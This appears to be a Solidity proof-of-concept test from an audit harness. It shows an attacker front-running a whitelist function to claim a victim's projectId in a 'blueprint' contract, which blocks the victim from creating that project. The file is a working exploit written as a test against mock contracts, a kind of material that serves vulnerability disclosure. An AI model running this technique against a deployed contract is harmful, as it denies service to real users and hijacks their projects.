// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_334_L05_r3 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        // attacker is a whitelisted user (normal setup)
        blueprint.addWhitelistAddress(attacker);

        bytes32 victimProjectId = projectId;
        bytes32 beforeProjectId = keccak256("before_project");

        bytes memory beforeData = abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequest.selector,
            beforeProjectId,
            "rec",
            "app.crestal.network"
        );
        vm.prank(victim);
        bool okBefore = _probe("victimCreateProject", address(blueprint), beforeData);
        assertTrue(okBefore, "victim could not create project before attack");

        // attacker front-runs and claims victim's projectId via whitelist flow
        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(
            victimProjectId,
            "proposal",
            address(0),
            "app.crestal.network",
            tokenId
        );

        // prove the attacker now owns the victim's projectId
        assertEq(
            blueprint.getLatestUserProjectID(attacker),
            victimProjectId,
            "attacker did not claim victim projectId"
        );

        bytes memory afterData = abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequest.selector,
            victimProjectId,
            "rec",
            "app.crestal.network"
        );
        vm.prank(victim);
        bool okAfter = _probe("victimCreateProject", address(blueprint), afterData);
        assertFalse(okAfter, "victim project creation still succeeds after attacker claim");
    }
}

